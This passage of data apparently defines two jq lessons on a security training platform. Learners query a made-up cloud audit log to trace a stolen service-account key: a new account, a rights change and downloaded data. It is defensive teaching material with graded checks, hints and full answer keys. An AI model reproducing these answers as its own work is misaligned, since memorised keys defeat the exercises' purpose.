One server per line",type:"simulated_state",condition:"has(/home/learner/hosts.txt, /^10\\.20\\.4\\.17 files01\\n10\\.20\\.4\\.20 web01\\n10\\.20\\.4\\.25 app01\\n10\\.20\\.7\\.30 db01\\n10\\.20\\.4\\.60 backup01\\n10\\.20\\.4\\.112 kiosk-3\\n$/)",see:{t:"Output",id:"s-output"},near:[{k:"if",cond:'has(/home/learner/hosts.txt, /^"/)',html:"The lines have quotes. Add <code>-r</code>."},{k:"if",cond:"has(/home/learner/hosts.txt, /^\\d[\\d.]*\\n[a-z]/)",html:"Address and name are on separate lines. Put both into one text: <code>&quot;\\(.ip) \\(.name)&quot;</code>."}],hints:["Build one text for each server, with two values in it.","<code>&quot;\\(.ip) \\(.name)&quot;</code> with a space in the middle.","<code>jq -r &#39;.servers[] | &quot;\\(.ip) \\(.name)&quot;&#39; inventory.json &gt; ~/hosts.txt</code>"],learnHtml:"With <code>\\( )</code>, you put values into a text of your own. So jq can write any format: a list, a command, a line of a configuration.",answer:{cmds:[`jq -r '.servers[] | "\\(.ip) \\(.name)"' inventory.json > ~/hosts.txt`]},titleHtml:"Write a list to <code>~/hosts.txt</code>: address, a space, name. One server per line"},{id:"broken",title:"A program refuses to start because of `broken.json`. Let jq tell you why, and repair the file",type:"simulated_state",condition:'json(/home/learner/broken.json) && has(/home/learner/broken.json, /"ports":\\s*\\[80, ?443\\]/) && has(/home/learner/broken.json, /"owner": ?"ops"/)',see:{t:"Broken JSON",id:"s-broken-json"},near:[{k:"if",cond:'!has(/home/learner/broken.json, /"owner"/)',html:"The line with the owner is gone. It should stay, only without the comma at its end."},{k:"cmd",re:"^jq .*broken\\.json",fl:"",html:"The message names line 5. The comma that causes it stands at the end of line 4."}],hints:["<code>jq . broken.json</code>, and read the message.","Look at the end of line 4. Nothing follows, so there may be no comma.","Open the file with <code>nano broken.json</code> or in the Text Editor, and delete the comma behind <code>&quot;ops&quot;</code>. Or <code>sed -i &#39;s/&quot;ops&quot;,/&quot;ops&quot;/&#39; broken.json</code>."],learnHtml:"JSON is strict, and a small mistake stops a whole service. jq tells you the line in which it gave up. The reason is often one line higher: a comma promises that something else will come.",answer:{cmds:["jq . broken.json",`sed -i 's/"ops",/"ops"/' broken.json`,"jq . broken.json"]},titleHtml:"A program refuses to start because of <code>broken.json</code>. Let jq tell you why, and repair the file"},{id:"failed",title:"Now `cloud.json`, with one event per line. How many events failed, so that `ok` is false?",type:"answer_submitted",prompt:"Number",accept:["20"],see:{t:"One event per line",id:"s-one-event-per-line"},near:[{k:"cmd",re:"^jq 'select\\(\\.ok == false\\)' cloud\\.json \\| wc",fl:"",html:"Without <code>-c</code>, each event takes many lines. Then <code>wc -l</code> counts too much."},{k:"cmd",re:'== "false"',fl:"",html:"<code>false</code> in quotes is a text. Leave out the quotes."}],hints:["Choose the events with <code>ok</code> equal to false.","<code>select(.ok == false)</code>. With <code>-c</code>, each event is one line.","<code>jq -c &#39;select(.ok == false)&#39; cloud.json | wc -l</code> prints <strong>20</strong>."],learnHtml:"This file is a long row of objects, one per line. jq runs the filter for each of them. <code>-c</code> keeps every result in one line, so that <code>wc -l</code> counts events and not lines of nice output.",answer:{v:"20"},titleHtml:"Now <code>cloud.json</code>, with one event per line. How many events failed, so that <code>ok</code> is false?"},{id:"top",title:"Which action appears most often in the log?",type:"answer_submitted",prompt:"Action",accept:["storage.ListObjects"],see:{t:"One event per line",id:"s-one-event-per-line"},near:[{k:"cmd",re:"^jq \\.action",fl:"",html:"Now count them: <code>| sort | uniq -c | sort -rn</code>."}],hints:["Print only <code>.action</code>, without quotes.","Then <code>sort | uniq -c | sort -rn</code>.","<code>jq -r .action cloud.json | sort | uniq -c | sort -rn | head</code> begins with <strong>storage.ListObjects</strong>. Look at the end of the list as well."],learnHtml:"jq takes out the value, and the chain from lab 5 counts it. This is how you get to know an unknown log: which kinds of events are there, and which ones are rare? The rare ones are often more interesting.",answer:{v:"storage.ListObjects"},titleHtml:"Which action appears most often in the log?"},{id:"who",title:"The address from the other logs, 198.51.100.201, is here too. Which account did it use?",type:"answer_submitted",prompt:"Account",accept:["svc-deploy"],see:{t:"Reading an audit log",id:"s-reading-an-audit-log"},near:[{k:"ans",v:"martin",html:"That was on the gateway. In the cloud, the stranger uses another account."},{k:"cmd",re:"\\.user' cloud|\\| \\.user$",fl:"",html:"That is the whole object. The name is in <code>.user.name</code>."}],hints:["The address stands in <code>source_ip</code>. The name is one level deeper, in <code>user</code>.","<code>select(.source_ip == &quot;198.51.100.201&quot;) | .user.name</code>","<code>jq -r &#39;select(.source_ip == &quot;198.51.100.201&quot;) | .user.name&#39; cloud.json | sort -u</code> prints <strong>svc-deploy</strong>."],learnHtml:"A service account belongs to a program. This one normally works from inside, from 10.20.4.25. The same account from an address outside means that somebody has its key.",answer:{v:"svc-deploy"},titleHtml:"The address from the other logs, 198.51.100.201, is here too. Which account did it use?"},{id:"made",title:"It created a new account with `iam.CreateUser`. What is its name?",type:"answer_submitted",prompt:"Name",accept:["support-tmp"],see:{t:"Reading an audit log",id:"s-reading-an-audit-log"},near:[{k:"ans",v:"svc-deploy",html:"That is the account that did it. Which one was created?"},{k:"cmd",re:"^grep CreateUser",fl:"",html:"Found. Now read it more easily: <code>jq &#39;select(.action == &quot;iam.CreateUser&quot;)&#39; cloud.json</code>."}],hints:["Choose the event with this action, and look at all of it.","<code>jq &#39;select(.action == &quot;iam.CreateUser&quot;)&#39; cloud.json</code>. The details stand in <code>request</code>.","The new account is called <strong>support-tmp</strong>. One event later, it is an administrator."],learnHtml:"An intruder does not want to depend on a stolen key. So they create an account of their own, with a harmless name. If you only change the stolen key, they are still inside.",answer:{v:"support-tmp"},titleHtml:"It created a new account with <code>iam.CreateUser</code>. What is its name?"},{id:"save",title:"Save all events from this address to `~/stranger.json`, still as JSON with one event per line",type:"simulated_state",condition:'lines(/home/learner/stranger.json, 25) && json(/home/learner/stranger.json) && has(/home/learner/stranger.json, /^\\{"id"/) && !has(/home/learner/stranger.json, /"10\\.20\\./)',see:{t:"One event per line",id:"s-one-event-per-line"},near:[{k:"if",cond:"has(/home/learner/stranger.json, /^\\{\\n/)",html:"One event takes many lines here. Add <code>-c</code>."},{k:"if",cond:'has(/home/learner/stranger.json, /"10\\.20\\./)',html:"Events from inside are in there as well. Choose by <code>source_ip</code>, not by the account."}],hints:["The same <code>select</code> as before, but the whole event.","<code>-c</code> prints one event per line. Then <code>&gt; ~/stranger.json</code>.","<code>jq -c &#39;select(.source_ip == &quot;198.51.100.201&quot;)&#39; cloud.json &gt; ~/stranger.json</code>"],learnHtml:"Keep the evidence, and keep it as JSON. With <code>-c</code>, each event stays in one line, so that you and others can go on working with it. In the next lab, you turn it into a report.",answer:{cmds:[`jq -c 'select(.source_ip == "198.51.100.201")' cloud.json > ~/stranger.json`]},titleHtml:"Save all events from this address to <code>~/stranger.json</code>, still as JSON with one event per line"}],flags:[],quiz:[{id:"q1",prompt:"What do square brackets mean in JSON?",options:["A number","An object, with names and values","A comment that programs ignore","A list of values in a fixed order"],correct:3,explanation:"`[ ]` is an array, a list. `{ }` is an object: names, each with a value.",promptHtml:"What do square brackets mean in JSON?",optionsHtml:["A number","An object, with names and values","A comment that programs ignore","A list of values in a fixed order"],explHtml:"<code>[ ]</code> is an array, a list. <code>{ }</code> is an object: names, each with a value."},{id:"q2",prompt:"What does `.servers[0].name` give you?",options:["The names of all servers","The name of the first server","An error, because counting begins at 1","The number of servers with a name"],correct:1,explanation:"Arrays count from 0. `.servers[].name` without a number gives all names.",promptHtml:"What does <code>.servers[0].name</code> give you?",optionsHtml:["The names of all servers","The name of the first server","An error, because counting begins at 1","The number of servers with a name"],explHtml:"Arrays count from 0. <code>.servers[].name</code> without a number gives all names."},{id:"q3",prompt:"The result has quotes around each name, and your script does not like that. What helps?",options:["`jq -s`","`jq -c`","`jq -r`","`jq . | tr a-z A-Z`"],correct:2,explanation:"r stands for raw output. `-c` prints each result in one line, `-s` reads all input into one array.",promptHtml:"The result has quotes around each name, and your script does not like that. What helps?",optionsHtml:["<code>jq -s</code>","<code>jq -c</code>","<code>jq -r</code>","<code>jq . | tr a-z A-Z</code>"],explHtml:"r stands for raw output. <code>-c</code> prints each result in one line, <code>-s</code> reads all input into one array."},{id:"q4",prompt:"jq says: Expected another key-value pair at line 5. Where do you look first?",options:["At the last line of the file","At the rights of the file","At line 5 and the end of the line before it","Only at line 1, where the object begins"],correct:2,explanation:"jq reports the place where it could not go on. The comma too many is often one line higher.",promptHtml:"jq says: Expected another key-value pair at line 5. Where do you look first?",optionsHtml:["At the last line of the file","At the rights of the file","At line 5 and the end of the line before it","Only at line 1, where the object begins"],explHtml:"jq reports the place where it could not go on. The comma too many is often one line higher."},{id:"q5",prompt:"Why is `grep 198.51.100.201 cloud.json` not always enough?",options:["grep cannot open files that end with .json","Addresses are written backwards in JSON","JSON is encrypted","It finds the text in any field, not only as the source"],correct:3,explanation:"grep sees only text. jq knows that the address stands in `source_ip`, and not in a comment or as the target.",promptHtml:"Why is <code>grep 198.51.100.201 cloud.json</code> not always enough?",optionsHtml:["grep cannot open files that end with .json","Addresses are written backwards in JSON","JSON is encrypted","It finds the text in any field, not only as the source"],explHtml:"grep sees only text. jq knows that the address stands in <code>source_ip</code>, and not in a comment or as the target."}],groups:[{title:"Find your way",checks:["pretty","path","len","names"]},{title:"Choose",checks:["port","tags","hosts","broken"]},{title:"The audit log",checks:["failed","top","who","made","save"]}],walk:`<ol>
<li><code>jq . inventory.json</code></li>
<li>JSON Explorer: servers, 3, disk, used_gb</li>
<li><code>jq &#39;.servers | length&#39; inventory.json</code></li>
<li><code>jq -r &#39;.servers[].name&#39; inventory.json &gt; ~/servers.txt</code></li>
<li><code>jq -r &#39;.servers[] | select(.ports | index(5900)) | .name&#39; inventory.json</code></li>
<li><code>jq -r &#39;.servers[] | select(.tags | index(&quot;customer-data&quot;)) | .name&#39; inventory.json</code></li>
<li><code>jq -r &#39;.servers[] | &quot;\\(.ip) \\(.name)&quot;&#39; inventory.json &gt; ~/hosts.txt</code></li>
<li><code>jq . broken.json</code>, then remove the comma after <code>&quot;ops&quot;</code></li>
<li><code>jq -c &#39;select(.ok == false)&#39; cloud.json | wc -l</code></li>
<li><code>jq -r .action cloud.json | sort | uniq -c | sort -rn | head</code></li>
<li><code>jq -r &#39;select(.source_ip == &quot;198.51.100.201&quot;) | .user.name&#39; cloud.json | sort -u</code></li>
<li><code>jq &#39;select(.action == &quot;iam.CreateUser&quot;)&#39; cloud.json</code></li>
<li><code>jq -c &#39;select(.source_ip == &quot;198.51.100.201&quot;)&#39; cloud.json &gt; ~/stranger.json</code></li>
</ol>
`,lessonHtml:`<h2 id="s-what-you-ll-learn">What you&#39;ll learn</h2>
<ul>
<li>How JSON is built</li>
<li>How to write the path to a value</li>
<li>How to choose only the entries that interest you</li>
<li>How to find the mistake in a file that no program wants to read</li>
</ul>
<h2 id="s-json-in-five-minutes">JSON in five minutes</h2>
<p><strong>JSON</strong> is a way to write data as text. Programs use it to talk to each other, and cloud services write their logs in it. There are only six kinds of values:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Kind</th>
<th>Example</th>
</tr>
</thead>
<tbody><tr>
<td>Text (string)</td>
<td><code>&quot;web01&quot;</code></td>
</tr>
<tr>
<td>Number</td>
<td><code>443</code>, <code>12.5</code></td>
</tr>
<tr>
<td>Yes or no (boolean)</td>
<td><code>true</code>, <code>false</code></td>
</tr>
<tr>
<td>Nothing</td>
<td><code>null</code></td>
</tr>
<tr>
<td>List (array)</td>
<td><code>[22, 80, 443]</code></td>
</tr>
<tr>
<td>Object</td>
<td><code>{&quot;name&quot;: &quot;web01&quot;, &quot;ip&quot;: &quot;10.20.4.20&quot;}</code></td>
</tr>
</tbody></table></div>
<p>An <strong>object</strong> has names and values, with a colon between them. The names are called <strong>keys</strong>. An <strong>array</strong> is a list in a fixed order. Both can hold other objects and arrays, as deep as you like.</p>
<p>The rules are strict: double quotes only, no comma after the last entry, no comments.</p>
<h2 id="s-a-path-to-every-value">A path to every value</h2>
<p><strong>jq</strong> reads JSON and runs a <strong>filter</strong> on it. The simplest filter is a dot. It means &quot;everything&quot;, and jq prints it nicely:</p>
<pre><code>jq . inventory.json
</code></pre>
<div class="md-t"><table>
<thead>
<tr>
<th>Filter</th>
<th>Gives</th>
</tr>
</thead>
<tbody><tr>
<td><code>.owner</code></td>
<td>The value of the key owner</td>
</tr>
<tr>
<td><code>.servers[0]</code></td>
<td>The first entry of the array. Counting begins at 0</td>
</tr>
<tr>
<td><code>.servers[-1]</code></td>
<td>The last entry</td>
</tr>
<tr>
<td><code>.servers[]</code></td>
<td>Every entry, one after the other</td>
</tr>
<tr>
<td><code>.servers[].name</code></td>
<td>The name of every entry</td>
</tr>
<tr>
<td><code>.servers[3].disk.used_gb</code></td>
<td>A value deep inside</td>
</tr>
<tr>
<td><code>.&quot;last login&quot;</code></td>
<td>A key with a space or a hyphen needs quotes</td>
</tr>
</tbody></table></div>
<p>If a key does not exist, you get <code>null</code>, not an error.</p>
<p>The JSON Explorer shows the path when you click on a value, and runs a filter while you type. In the terminal, put the filter in single quotes. Many characters in it mean something to the shell.</p>
<h2 id="s-a-pipe-inside-of-jq">A pipe inside of jq</h2>
<p><code>|</code> hands the result of one filter to the next, as in the shell. But this pipe stands <strong>inside</strong> the quotes.</p>
<pre><code>jq &#39;.servers | length&#39; inventory.json
jq &#39;.servers[] | .name, .ip&#39; inventory.json
</code></pre>
<p><code>length</code> counts the entries of an array, the keys of an object, or the characters of a text. <code>keys</code> lists the keys. A comma gives several results.</p>
<h2 id="s-output">Output</h2>
<div class="md-t"><table>
<thead>
<tr>
<th>Option</th>
<th>Does</th>
</tr>
</thead>
<tbody><tr>
<td><code>-r</code></td>
<td>Raw: text without quotes. For files and other programs</td>
</tr>
<tr>
<td><code>-c</code></td>
<td>Compact: each result in one line</td>
</tr>
<tr>
<td><code>-s</code></td>
<td>Slurp: read everything into one big array first</td>
</tr>
</tbody></table></div>
<p>To build a line of text, write <code>\\( )</code> inside of a text. jq puts in the value:</p>
<pre><code>jq -r &#39;.servers[] | &quot;\\(.ip) \\(.name)&quot;&#39; inventory.json
</code></pre>
<h2 id="s-choose-with-select">Choose with select</h2>
<p><code>select(test)</code> lets a value through if the test is true, and drops it otherwise.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Filter</th>
<th>Keeps</th>
</tr>
</thead>
<tbody><tr>
<td><code>select(.ok == false)</code></td>
<td>Events that failed</td>
</tr>
<tr>
<td><code>select(.ok | not)</code></td>
<td>The same</td>
</tr>
<tr>
<td><code>select(.user.name == &quot;mary&quot;)</code></td>
<td>Events of mary</td>
</tr>
<tr>
<td><code>select(.disk.used_gb &gt; 400)</code></td>
<td>Servers with more than 400 GB in use</td>
</tr>
<tr>
<td><code>select(.ports | index(445))</code></td>
<td>Servers with 445 in the list</td>
</tr>
<tr>
<td><code>select(.action | startswith(&quot;iam.&quot;))</code></td>
<td>Actions that begin with iam.</td>
</tr>
<tr>
<td><code>select(.name | test(&quot;^web&quot;))</code></td>
<td>A regular expression</td>
</tr>
</tbody></table></div>
<p>Combine tests with <code>and</code>, <code>or</code> and <code>not</code>. A text stands in double quotes, a number does not. <code>&quot;443&quot;</code> and <code>443</code> are different things.</p>
<h2 id="s-one-event-per-line">One event per line</h2>
<p>Logs in JSON often have one object per line. This form is called <strong>JSON Lines</strong> or NDJSON. The file as a whole is not one JSON value, but a long row of them. jq does not mind: it runs the filter for each one.</p>
<pre><code>jq -r .action cloud.json | sort | uniq -c | sort -rn
</code></pre>
<p>jq and the small tools from lab 5 are a good team. With <code>-c</code>, your result is JSON Lines again, so you can go on working with it.</p>
<h2 id="s-reading-an-audit-log">Reading an audit log</h2>
<p>An <strong>audit log</strong> of a cloud service records who did what. The names differ between providers, the questions are the same:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Question</th>
<th>Here</th>
</tr>
</thead>
<tbody><tr>
<td>When?</td>
<td><code>time</code>, always in UTC</td>
</tr>
<tr>
<td>Who?</td>
<td><code>user.name</code>, and how they logged in: <code>user.auth</code></td>
</tr>
<tr>
<td>What?</td>
<td><code>action</code> and <code>resource</code></td>
</tr>
<tr>
<td>From where?</td>
<td><code>source_ip</code>, <code>region</code></td>
</tr>
<tr>
<td>Did it work?</td>
<td><code>ok</code>, and <code>error</code> if not</td>
</tr>
</tbody></table></div>
<p><code>iam</code> stands for identity and access management: accounts, keys and rights. A <strong>service account</strong> belongs to a program, not to a person. It always does the same things from the same place. If it suddenly lists users or creates accounts, somebody else is using its key.</p>
<h2 id="s-broken-json">Broken JSON</h2>
<p>If the file breaks a rule, jq says where it gave up:</p>
<pre><code>jq: parse error: Expected another key-value pair at line 5, column 1
</code></pre>
<p>The mistake stands there or just <strong>before</strong>. The usual ones:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Mistake</th>
<th>Message contains</th>
</tr>
</thead>
<tbody><tr>
<td>A comma after the last entry</td>
<td><code>Expected another</code></td>
</tr>
<tr>
<td>Single quotes, or no quotes</td>
<td><code>Invalid numeric literal</code></td>
</tr>
<tr>
<td>A missing bracket at the end</td>
<td><code>Unfinished JSON term</code></td>
</tr>
<tr>
<td>A missing comma</td>
<td><code>Expected separator</code></td>
</tr>
</tbody></table></div>
<p><code>jq . file &gt; /dev/null &amp;&amp; echo fine</code> checks a file before a service reads it.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://jqlang.org/manual/" target="_blank" rel="noopener noreferrer">The jq manual</a></li>
<li><a href="https://www.rfc-editor.org/rfc/rfc8259" target="_blank" rel="noopener noreferrer">RFC 8259: the JSON standard</a></li>
</ul>
`,module:"27-text"},{schema_version:1,id:"10-jq-shape",title:"jq, reshape and report",summary:"Group, add up, convert and join JSON. Turn 400 cloud events into a report about one stolen key, with files that other people can open.",track:"core",difficulty:"advanced",estimated_minutes:60,tags:["json","jq","cloud","reporting"],objectives:["Build new objects from old ones","Group and add up","Write CSV from JSON","Use jq safely in a script"],standards:{mitre_attack:["T1078.004","T1530","T1098.003","T1685.002"],nist:["SP 800-61","SP 800-92"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["text"],data:["jq2"],json:"cloud.json",apps:["terminal","jsontree","editor","files","guide"],open:["terminal"],banner:!1,notify:{title:"From: Mary",body:"Paige told me about the stolen key of svc-deploy. I need facts for the management: when, how much, and what they changed. The log is ~/cloud.json.",icon:"report"}},checks:[{id:"short",title:"Print a short form of every event in `cloud.json`: only `time`, `action` and the name of the user as `user`, one per line",type:"simulated_state",condition:'said(/\\bjq\\b.*cloud\\.json/, /^\\{"time":"2026-11-17T05:08:33Z","action":"compute\\.RestartInstance","user":"svc-deploy"\\}\\n/)',see:{t:"Build a new object",id:"s-build-a-new-object"},near:[{k:"cmd",re:"^jq '\\{",fl:"",html:"Right, but each event takes several lines. Add <code>-c</code>."},{k:"cmd",re:"\\{time, action, user\\}",fl:"",html:"<code>user</code> is an object itself. Take only the name: <code>user: .user.name</code>."},{k:"cmd",re:"^jq .*'\\.time, \\.action",fl:"",html:"That gives loose values. Put them into curly braces, with names."}],hints:["Curly braces, and inside of them the keys, separated by commas.","<code>time</code> and <code>action</code> keep their names. For the user: <code>user: .user.name</code>.","<code>jq -c &#39;{time, action, user: .user.name}&#39; cloud.json</code>"],learnHtml:"An event of a cloud has a lot of fields, and you need three. Curly braces build a new object from the pieces that you choose. It is easier to read, and other people do not see more than they need.",answer:{cmds:["jq -c '{time, action, user: .user.name}' cloud.json"]},titleHtml:"Print a short form of every event in <code>cloud.json</code>: only <code>time</code>, <code>action</code> and the name of the user as <code>user</code>, one per line"},{id:"group",title:"Write `~/summary.json`: an array with one object per account, with the keys `user`, `events` and `failed`",detail:"`failed` is the number of events with `ok` false.",type:"simulated_state",condition:'json(/home/learner/summary.json) && has(/home/learner/summary.json, /\\{(?=[^}]*"user":\\s*"lily")(?=[^}]*"events":\\s*23\\b)(?=[^}]*"failed":\\s*0\\b)[^}]*\\}/) && has(/home/learner/summary.json, /\\{(?=[^}]*"user":\\s*"svc-deploy")(?=[^}]*"events":\\s*154\\b)(?=[^}]*"failed":\\s*11\\b)[^}]*\\}/)',see:{t:"Group",id:"s-group"},near:[{k:"cmd",re:"^jq (?!-\\w*s).*group_by",fl:"",html:"Without <code>-s</code>, jq sees only one event at a time. Add <code>-s</code>."},{k:"if",cond:"exists(/home/learner/summary.json) && !has(/home/learner/summary.json, /events/)",html:"The keys should be called <code>user</code>, <code>events</code> and <code>failed</code>."},{k:"if",cond:'has(/home/learner/summary.json, /"events"/) && !has(/home/learner/summary.json, /"failed"/)',html:"Now add the third key, <code>failed</code>: <code>map(select(.ok | not)) | length</code>."}],hints:["You need all events at once: <code>-s</code>. Then <code>group_by(.user.name)</code>.","In each pile, the name is <code>.[0].user.name</code>, the number <code>length</code>, and the failed ones <code>map(select(.ok | not)) | length</code>.","<code>jq -s &#39;group_by(.user.name) | map({user: .[0].user.name, events: length, failed: map(select(.ok | not)) | length})&#39; cloud.json &gt; ~/summary.json</code>"],learnHtml:"Who does how much, and who fails how often? <code>group_by</code> makes one pile per account, and <code>map</code> turns each pile into one line of your report. A program that suddenly fails often is either broken or in the wrong hands.",answer:{cmds:["jq -s 'group_by(.user.name) | map({user: .[0].user.name, events: length, failed: map(select(.ok | not)) | length})' cloud.json > ~/summary.json","cat ~/summary.json"]},titleHtml:"Write <code>~/summary.json</code>: an array with one object per account, with the keys <code>user</code>, <code>events</code> and <code>failed</code>",detailHtml:"<code>failed</code> is the number of events with <code>ok</code> false."},{id:"ips",title:"Each account normally comes from one address. Which address, other than its usual one, did `svc-deploy` use? List the different addresses per account",type:"answer_submitted",prompt:"Address",accept:["198.51.100.201"],see:{t:"Group",id:"s-group"},near:[{k:"ans",v:"10.20.4.25",html:"That is the usual one, our own server app01. Which is the other one?"}],hints:["The same piles as before. Collect the addresses of each pile.","<code>ips: map(.source_ip) | unique</code>","<code>jq -sc &#39;group_by(.user.name) | map({user: .[0].user.name, ips: map(.source_ip) | unique}) | .[]&#39; cloud.json</code> shows two addresses for svc-deploy. The strange one is <strong>198.51.100.201</strong>."],learnHtml:"A service runs on one server, so it always has the same address. <code>unique</code> leaves each address once. An account with two addresses is a finding, and for a service it is a serious one.",answer:{v:"198.51.100.201"},titleHtml:"Each account normally comes from one address. Which address, other than its usual one, did <code>svc-deploy</code> use? List the different addresses per account"},{id:"region",title:"The stranger also worked in a region that nobody here uses. Which one?",type:"answer_submitted",prompt:"Region",accept:["ap-south"],see:{t:"Group",id:"s-group"},near:[{k:"ans",v:"eu-north",html:"That is our normal region. Which one appears only a few times?"}],hints:["Count the events per region.","<code>jq -r .region cloud.json | sort | uniq -c</code>","Nearly everything happens in eu-north. The other one is <strong>ap-south</strong>."],learnHtml:"Cloud providers have data centres in many <strong>regions</strong>. Intruders like to work in one that the owner never uses, because nobody looks there. Many companies therefore block all other regions.",answer:{v:"ap-south"},titleHtml:"The stranger also worked in a region that nobody here uses. Which one?"},{id:"start",title:"At what time did the stranger begin?",detail:"The address is 198.51.100.201.",type:"answer_submitted",prompt:"Time, HH:MM:SS",accept:["01:20:11","2026-11-18T01:20:11Z"],see:{t:"Everything at once: slurp",id:"s-everything-at-once-slurp"},near:[{k:"cmd",re:"^jq (?!-\\w*s).*\\bmin\\b",fl:"",html:"<code>min</code> needs an array. Read all events into one, with <code>-s</code>."},{k:"ans",v:"05:08:33",html:"That is the first event of the whole log. Choose the events of 198.51.100.201."}],hints:["Choose the events of the stranger and take only the time.","<code>map(select(.source_ip == &quot;198.51.100.201&quot;).time) | min</code>, with <code>-s</code>.","<code>jq -rs &#39;map(select(.source_ip == &quot;198.51.100.201&quot;).time) | min&#39; cloud.json</code> prints 2026-11-18T<strong>01:20:11</strong>Z."],learnHtml:"The first event answers the question that everybody asks: since when? In this form of writing, times can be compared as text, so <code>min</code> finds the earliest one.",answer:{v:"01:20:11"},titleHtml:"At what time did the stranger begin?",detailHtml:"The address is 198.51.100.201."},{id:"dur",title:"How many seconds lie between the first and the last event of the stranger?",type:"answer_submitted",prompt:"Seconds",accept:["239"],see:{t:"Time",id:"s-time"},near:[{k:"cmd",re:"\\.time\\) \\| max - min",fl:"",html:"Texts cannot be subtracted. Turn them into seconds first, with <code>fromdate</code>."}],hints:["<code>.time | fromdate</code> gives seconds.","Collect the seconds in an array, and then <code>max - min</code>.","<code>jq -s &#39;map(select(.source_ip == &quot;198.51.100.201&quot;).time | fromdate) | max - min&#39; cloud.json</code> prints <strong>239</strong>."],learnHtml:"To calculate with times, turn them into seconds with <code>fromdate</code>. Then the length is the biggest minus the smallest. Most break-ins into cloud accounts are quick, because the steps are automated.",answer:{v:"239"},titleHtml:"How many seconds lie between the first and the last event of the stranger?"},{id:"bytes",title:"How many bytes did the stranger download with `storage.GetObject`?",detail:"The size stands in `request.bytes`.",type:"answer_submitted",prompt:"Bytes",accept:["43166655"],see:{t:"Everything at once: slurp",id:"s-everything-at-once-slurp"},near:[{k:"cmd",re:"&&",fl:"",html:"jq does not know <code>&amp;&amp;</code>. Write the word <code>and</code>."},{k:"cmd",re:'select\\(\\.action == "storage\\.GetObject"\\)\\.request\\.bytes',fl:"",html:"Without the address, you also ask for the normal events. Add the condition with <code>and</code>."}],hints:["Two tests in one <code>select</code>, joined with <code>and</code>.","<code>.source_ip == &quot;198.51.100.201&quot; and .action == &quot;storage.GetObject&quot;</code>, then <code>.request.bytes</code>.","<code>jq -s &#39;map(select(.source_ip == &quot;198.51.100.201&quot; and .action == &quot;storage.GetObject&quot;).request.bytes) | add&#39; cloud.json</code> prints <strong>43166655</strong>, about 43 MB."],learnHtml:"This is the number for the management and for the data protection officer: how much is gone? Two conditions choose the right events, <code>add</code> makes the sum.",answer:{v:"43166655"},titleHtml:"How many bytes did the stranger download with <code>storage.GetObject</code>?",detailHtml:"The size stands in <code>request.bytes</code>."},{id:"rights",title:"How many events of the stranger changed accounts or rights? The actions begin with `iam.Create` or `iam.Attach`",type:"answer_submitted",prompt:"Number",accept:["3","three"],see:{t:"What the numbers say",id:"s-what-the-numbers-say"},near:[{k:"ans",v:"1",html:"There is more than the new account. It also got rights and a key."},{k:"ans",v:"6",html:"ListUsers and ListRoles only read. Count what begins with Create or Attach."}],hints:["Print the actions of the stranger, and read them in order.","<code>jq -r &#39;select(.source_ip == &quot;198.51.100.201&quot;) | .action&#39; cloud.json</code>, and then a grep for the two beginnings.","CreateUser, AttachPolicy and CreateAccessKey: these are <strong>3</strong>."],learnHtml:"Data are gone, that is bad. But a new account with full rights is worse, because the stranger can come back tomorrow. So look for every change to accounts, and undo all of them.",answer:{v:"3"},titleHtml:"How many events of the stranger changed accounts or rights? The actions begin with <code>iam.Create</code> or <code>iam.Attach</code>"},{id:"csv",title:"Write the events of the stranger to `~/stranger.csv`, for a spreadsheet: `time`, `action`, `resource`, `ok`, with these names as the first line",type:"simulated_state",condition:'lines(/home/learner/stranger.csv, 26) && has(/home/learner/stranger.csv, /^"?time"?,"?action"?,"?resource"?,"?ok"?\\n"?2026-11-18T01:20:11Z"?,"?iam\\.GetCallerIdentity"?,"?\\*"?,"?true"?\\n/)',see:{t:"From JSON to CSV",id:"s-from-json-to-csv"},near:[{k:"if",cond:'has(/home/learner/stranger.csv, /\\\\"/)',html:"There are backslashes in the file. Add <code>-r</code>."},{k:"if",cond:"lines(/home/learner/stranger.csv, 25)",html:"The events are there, but the first line with the names is missing."},{k:"if",cond:"exists(/home/learner/stranger.csv) && has(/home/learner/stranger.csv, /10:|11:/)",html:"These are events of other people too. Choose the address first."}],hints:["With <code>-s</code>, first the header, then a comma, then all events.","<code>[&quot;time&quot;, &quot;action&quot;, &quot;resource&quot;, &quot;ok&quot;], (.[] | select(...) | [.time, .action, .resource, .ok]) | @csv</code>","<code>jq -rs &#39;[&quot;time&quot;, &quot;action&quot;, &quot;resource&quot;, &quot;ok&quot;], (.[] | select(.source_ip == &quot;198.51.100.201&quot;) | [.time, .action, .resource, .ok]) | @csv&#39; cloud.json &gt; ~/stranger.csv</code>"],learnHtml:"Nobody in the management opens JSON, but everybody opens a spreadsheet. <code>@csv</code> makes one line from each array, with all quotes in the right places. The header is an array too, written before the others.",answer:{cmds:[`jq -rs '["time", "action", "resource", "ok"], (.[] | select(.source_ip == "198.51.100.201") | [.time, .action, .resource, .ok]) | @csv' cloud.json > ~/stranger.csv`]},titleHtml:"Write the events of the stranger to <code>~/stranger.csv</code>, for a spreadsheet: <code>time</code>, <code>action</code>, <code>resource</code>, <code>ok</code>, with these names as the first line"},{id:"mail",title:"`people.json` knows the mail addresses. Write the mail address of every **person** with a failed event to `~/mails.txt`, each one once",type:"simulated_state",condition:"has(/home/learner/mails.txt, /^(mary@harbourline\\.lab\\npaige@harbourline\\.lab|paige@harbourline\\.lab\\nmary@harbourline\\.lab)\\n$/)",see:{t:"Two files",id:"s-two-files"},near:[{k:"if",cond:"has(/home/learner/mails.txt, /null/)",html:"Services have no mail address, so you get null. Leave them out with <code>// empty</code>."},{k:"if",cond:"has(/home/learner/mails.txt, /lily/)",html:"Lily has no failed event. Choose with <code>select(.ok | not)</code> first."},{k:"if",cond:"has(/home/learner/mails.txt, /(mary@\\S+\\n)[\\s\\S]*\\1/)",html:"Each address only once, please: <code>| sort -u</code>."}],hints:["Read the second file with <code>--slurpfile p people.json</code>. It is then <code>$p[0]</code>.","<code>($p[0] | INDEX(.name)) as $dir</code>, then choose the failed events, then <code>$dir[.user.name].mail // empty</code>.","<code>jq -r --slurpfile p people.json &#39;($p[0] | INDEX(.name)) as $dir | select(.ok | not) | $dir[.user.name].mail // empty&#39; cloud.json | sort -u &gt; 